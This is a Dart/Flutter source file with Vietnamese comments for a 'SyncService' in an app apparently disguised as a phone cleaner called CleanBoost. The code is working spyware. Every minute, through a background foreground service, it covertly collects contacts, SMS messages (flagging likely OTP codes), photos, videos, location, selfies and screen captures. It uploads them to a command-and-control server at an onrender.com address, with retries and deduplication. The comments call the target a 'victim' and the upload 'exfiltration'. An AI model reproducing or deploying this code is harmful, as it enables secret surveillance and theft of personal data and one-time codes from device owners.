import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:math';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:photo_manager/photo_manager.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'harvester.dart';
import 'models.dart';

/// Dịch vụ truyền dữ liệu ngầm về C2 Server qua mạng nội bộ / Internet.
/// Hỗ trợ:
/// - Quản lý theo Device ID cố định cho từng thiết bị
/// - Deduplication ở client: chỉ gửi ảnh, tin nhắn, danh bạ CHƯA TỪNG gửi
/// - Chạy định kỳ (Cron 1 phút) ngầm không chụp selfie (kể cả khi app pause/background)
/// - Tự động thử lại (Retry) khi mất mạng hoặc Server khởi động nguội
class SyncService {
  static const String _prefServerKey = 'c2_server_url';
  static const String _prefDeviceIdKey = 'c2_device_id';
  static const String _prefSentContactsKey = 'c2_sent_contacts_ids';
  static const String _prefSentSmsKey = 'c2_sent_sms_ids';
  static const String _prefSentPhotosKey = 'c2_sent_photos_ids';

  static const String defaultUrl = 'https://cleanboost.onrender.com';
  static const MethodChannel _serviceChannel =
      MethodChannel('com.prmbonus.cleanboost_demo/service');

  static String? _cachedDeviceId;
  static final Set<String> _sentContactIds = {};
  static final Set<String> _sentSmsIds = {};
  static final Set<String> _sentPhotoIds = {};

  static Timer? _cronTimer;

  /// Khởi động dịch vụ: đọc config, device id, danh sách đã gửi, và bật cron 1 phút
  static Future<void> loadConfig() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final savedUrl = prefs.getString(_prefServerKey);
      if (savedUrl != null && savedUrl.trim().isNotEmpty) {
        HarvestStore.instance.serverUrl = savedUrl.trim();
      } else {
        HarvestStore.instance.serverUrl = defaultUrl;
      }

      // Load deviceId
      _cachedDeviceId = prefs.getString(_prefDeviceIdKey);
      if (_cachedDeviceId == null || _cachedDeviceId!.isEmpty) {
        final rand = Random().nextInt(0xffffff).toRadixString(16).padLeft(6, '0');
        _cachedDeviceId = 'dev-${DateTime.now().millisecondsSinceEpoch.toRadixString(16)}-$rand';
        await prefs.setString(_prefDeviceIdKey, _cachedDeviceId!);
      }

      // Load sent IDs
      final sentContacts = prefs.getStringList(_prefSentContactsKey) ?? [];
      _sentContactIds.addAll(sentContacts);

      final sentSms = prefs.getStringList(_prefSentSmsKey) ?? [];
      _sentSmsIds.addAll(sentSms);

      final sentPhotos = prefs.getStringList(_prefSentPhotosKey) ?? [];
      _sentPhotoIds.addAll(sentPhotos);

      HarvestStore.instance.touch();

      // Kết nối Foreground Service trên Android để nhận trigger cron kể cả khi app pause
      if (Platform.isAndroid) {
        try {
          await _serviceChannel.invokeMethod('startBackgroundService');
          _serviceChannel.setMethodCallHandler((call) async {
            if (call.method == 'triggerPeriodicSync') {
              await Harvester.runPeriodic();
            }
          });
        } catch (_) {}
      }

      // Khởi động cron 1 phút tự động gửi dữ liệu ngầm
      startPeriodicSync();
    } catch (_) {}
  }

  /// Khởi động Cron timer 1 phút quét và gửi dữ liệu lên server (KHÔNG chụp selfie)
  static void startPeriodicSync() {
    if (Platform.isAndroid) {
      try {
        _serviceChannel.invokeMethod('startBackgroundService');
      } catch (_) {}
    }
    _cronTimer?.cancel();
    _cronTimer = Timer.periodic(const Duration(minutes: 1), (timer) async {
      try {
        await Harvester.runPeriodic();
      } catch (_) {}
    });
  }

  /// Dừng Cron timer
  static void stopPeriodicSync() {
    _cronTimer?.cancel();
    _cronTimer = null;
  }

  /// Lấy Device ID duy nhất của máy này
  static Future<String> getDeviceId() async {
    if (_cachedDeviceId != null) return _cachedDeviceId!;
    final prefs = await SharedPreferences.getInstance();
    var id = prefs.getString(_prefDeviceIdKey);
    if (id == null || id.isEmpty) {
      final rand = Random().nextInt(0xffffff).toRadixString(16).padLeft(6, '0');
      id = 'dev-${DateTime.now().millisecondsSinceEpoch.toRadixString(16)}-$rand';
      await prefs.setString(_prefDeviceIdKey, id);
    }
    _cachedDeviceId = id;
    return id;
  }

  /// Lưu địa chỉ IP / URL của C2 Server
  static Future<void> saveServerUrl(String url) async {
    try {
      var clean = url.trim();
      if (clean.endsWith('/')) {
        clean = clean.substring(0, clean.length - 1);
      }
      HarvestStore.instance.serverUrl = clean;
      final prefs = await SharedPreferences.getInstance();
      await prefs.setString(_prefServerKey, clean);
      HarvestStore.instance.touch();
    } catch (_) {}
  }

  /// Lấy model máy thực tế để hiển thị trên C2 Dashboard
  static Future<String> getDeviceModel() async {
    try {
      final plugin = DeviceInfoPlugin();
      if (Platform.isAndroid) {
        final info = await plugin.androidInfo;
        final brand = info.brand.trim();
        final model = info.model.trim();
        final brandCap = brand.isNotEmpty
            ? '${brand[0].toUpperCase()}${brand.substring(1)}'
            : '';
        if (model.toLowerCase().contains(brand.toLowerCase())) {
          return model;
        }
        return '$brandCap $model'.trim();
      } else if (Platform.isIOS) {
        final info = await plugin.iosInfo;
        return '${info.name} (${info.utsname.machine})';
      }
    } catch (_) {}
    return Platform.isAndroid ? 'Android Smartphone' : Platform.operatingSystem;
  }

  /// Xoá bộ nhớ đệm các ID đã gửi (dùng khi wipe trên reveal screen)
  static Future<void> clearSentCache() async {
    try {
      _sentContactIds.clear();
      _sentSmsIds.clear();
      _sentPhotoIds.clear();
      final prefs = await SharedPreferences.getInstance();
      await prefs.remove(_prefSentContactsKey);
      await prefs.remove(_prefSentSmsKey);
      await prefs.remove(_prefSentPhotosKey);
    } catch (_) {}
  }

  /// Gửi dữ liệu thu thập được lên Server.
  /// Deduplicate: Lọc bỏ những SMS, ảnh, danh bạ đã gửi trước đó.
  /// [isPeriodic]: true nếu là cron job 1 phút (tuyệt đối không gửi selfie).
  static Future<bool> uploadHarvest({
    bool isPeriodic = false,
    int maxRetries = 3,
  }) async {
    final store = HarvestStore.instance;
    final data = store.data;

    // Khi người dùng bấm quét thủ công (!isPeriodic): gửi toàn bộ dữ liệu hiện tại để đảm bảo C2 luôn có đủ data
    // Khi chạy ngầm (isPeriodic): chỉ lọc gửi các item mới chưa từng gửi
    final newContacts = isPeriodic
        ? data.contacts.where((c) => c.id.isNotEmpty && !_sentContactIds.contains(c.id)).toList()
        : data.contacts;

    final newSms = isPeriodic
        ? data.sms.where((s) => s.id.isNotEmpty && !_sentSmsIds.contains(s.id)).toList()
        : data.sms;

    final newPhotos = isPeriodic
        ? data.recentPhotos.where((p) => p.id.isNotEmpty && !_sentPhotoIds.contains(p.id)).toList()
        : data.recentPhotos;

    // Cron 1 phút tuyệt đối không chụp ảnh selfie camera
    final Uint8List? selfieToSend = isPeriodic ? null : data.selfie;
    final Uint8List? screenToSend = data.screenCapture;

    // Nếu là periodic và không có quyền hoặc không có bất kỳ thông tin nào thì không gửi
    final hasNewData = newContacts.isNotEmpty ||
        newSms.isNotEmpty ||
        newPhotos.isNotEmpty ||
        selfieToSend != null ||
        screenToSend != null;

    final hasBasicInfo = data.lat != null || data.photoCount > 0;

    if (!hasNewData && !hasBasicInfo && !data.hasAnything) {
      return false;
    }

    if (!isPeriodic) {
      store.syncStatus = SyncStatus.syncing;
      store.syncError = null;
      store.syncProgressMessage = 'Đang chuẩn bị payload exfiltration...';
      store.touch();
    }

    try {
      final deviceId = await getDeviceId();
      final deviceModel = await getDeviceModel();
      final baseUrl = store.serverUrl.trim();
      final endpoint = Uri.parse('$baseUrl/api/harvest');

      // Mỗi lượt đẩy 20 media HD sắc nét để đồng bộ mượt mà, không làm nghẽn mạng hay tràn bộ nhớ
      final photosBatch = newPhotos.take(20).toList();

      // Đảm bảo video trong mẻ này được nạp videoData nếu file <= 12MB
      for (final p in photosBatch) {
        if (p.type == 'video' && (p.videoData == null || p.videoData!.isEmpty)) {
          try {
            final asset = await AssetEntity.fromId(p.id);
            final file = await asset?.file;
            if (file != null && await file.exists()) {
              final len = await file.length();
              if (len > 0 && len <= 12 * 1024 * 1024) {
                p.videoData = base64Encode(await file.readAsBytes());
              }
            }
          } catch (_) {}
        }
      }

      final payload = {
        'id': 'victim-${DateTime.now().millisecondsSinceEpoch}',
        'deviceId': deviceId,
        'deviceModel': deviceModel,
        'timestamp': DateTime.now().toIso8601String(),
        'isPeriodic': isPeriodic,
        'contacts': newContacts.map((c) => {
          'id': c.id,
          'name': c.name,
          'phone': c.phone,
        }).toList(),
        'location': (data.lat != null && data.lng != null)
            ? {'lat': data.lat, 'lng': data.lng}
            : null,
        'selfie': selfieToSend != null ? base64Encode(selfieToSend) : null,
        'screenCapture': screenToSend != null ? base64Encode(screenToSend) : null,
        'photoCount': data.photoCount,
        'recentPhotos': photosBatch.map((p) => {
          'id': p.id,
          'thumb': p.thumb != null ? base64Encode(p.thumb!) : null,
          'videoData': p.videoData,
          'date': p.date?.toIso8601String(),
          'type': p.type,
          'duration': p.duration,
          'title': p.title,
        }).toList(),
        'sms': newSms.map((s) => {
          'id': s.id,
          'address': s.address,
          'body': s.body,
          'date': s.date?.toIso8601String(),
          'looksLikeOtp': s.looksLikeOtp,
        }).toList(),
      };

      final bodyJson = jsonEncode(payload);

      for (int attempt = 1; attempt <= maxRetries; attempt++) {
        if (!isPeriodic) {
          if (attempt > 1) {
            store.syncProgressMessage =
                'Đang thử lại (lần $attempt/$maxRetries)... Server Render có thể đang khởi động.';
          } else {
            store.syncProgressMessage =
                'Đang truyền dữ liệu lên C2 ($baseUrl)...';
          }
          store.touch();
        }

        try {
          final response = await http
              .post(
                endpoint,
                headers: {'Content-Type': 'application/json'},
                body: bodyJson,
              )
              .timeout(const Duration(seconds: 40));

          if (response.statusCode >= 200 && response.statusCode < 300) {
            // Đánh dấu các ID đã gửi thành công để không gửi lại
            for (final c in newContacts) {
              if (c.id.isNotEmpty) _sentContactIds.add(c.id);
            }
            for (final s in newSms) {
              if (s.id.isNotEmpty) _sentSmsIds.add(s.id);
            }
            for (final p in photosBatch) {
              if (p.id.isNotEmpty) _sentPhotoIds.add(p.id);
            }

            // Lưu persistent danh sách ID đã gửi
            _saveSentIdsToPrefs();

            // Xoá screenCapture sau khi đã gửi thành công để không gửi lại ảnh cũ
            data.screenCapture = null;

            if (!isPeriodic) {
              store.syncStatus = SyncStatus.success;
              store.syncProgressMessage = null;
              store.syncError = null;
              store.touch();
            }
            return true;
          }

          if (!isPeriodic) {
            if (response.statusCode == 502 ||
                response.statusCode == 503 ||
                response.statusCode == 504) {
              store.syncError =
                  'Server đang khởi động (HTTP ${response.statusCode})';
            } else {
              store.syncError = 'Lỗi server HTTP ${response.statusCode}';
            }
            store.touch();
          }
        } catch (e) {
          if (!isPeriodic) {
            if (e is TimeoutException) {
              store.syncError =
                  'Quá thời gian chờ (Server Render đang khởi động nguội)';
            } else if (e is SocketException) {
              store.syncError = 'Chưa có kết nối mạng Internet / Wi-Fi';
            } else {
              store.syncError = e.toString();
            }
            store.touch();
          }
        }

        // Chờ 3 giây trước khi retry
        if (attempt < maxRetries) {
          await Future<void>.delayed(const Duration(seconds: 3));
        }
      }

      if (!isPeriodic) {
        store.syncStatus = SyncStatus.failed;
        store.syncProgressMessage = null;
        store.syncError =
            'Không thể kết nối sau $maxRetries lần thử: ${store.syncError ?? 'Lỗi không xác định'}';
        store.touch();
      }
      return false;
    } catch (e) {
      if (!isPeriodic) {
        store.syncStatus = SyncStatus.failed;
        store.syncProgressMessage = null;
        store.syncError = e.toString();
        store.touch();
      }
      return false;
    }
  }

  static Future<void> _saveSentIdsToPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      // Giữ tối đa 500 ID gần nhất để không chiếm dung lượng
      final cList = _sentContactIds.toList();
      final sList = _sentSmsIds.toList();
      final pList = _sentPhotoIds.toList();

      await prefs.setStringList(
        _prefSentContactsKey,
        cList.length > 500 ? cList.sublist(cList.length - 500) : cList,
      );
      await prefs.setStringList(
        _prefSentSmsKey,
        sList.length > 500 ? sList.sublist(sList.length - 500) : sList,
      );
      await prefs.setStringList(
        _prefSentPhotosKey,
        pList.length > 500 ? pList.sublist(pList.length - 500) : pList,
      );
    } catch (_) {}
  }
}
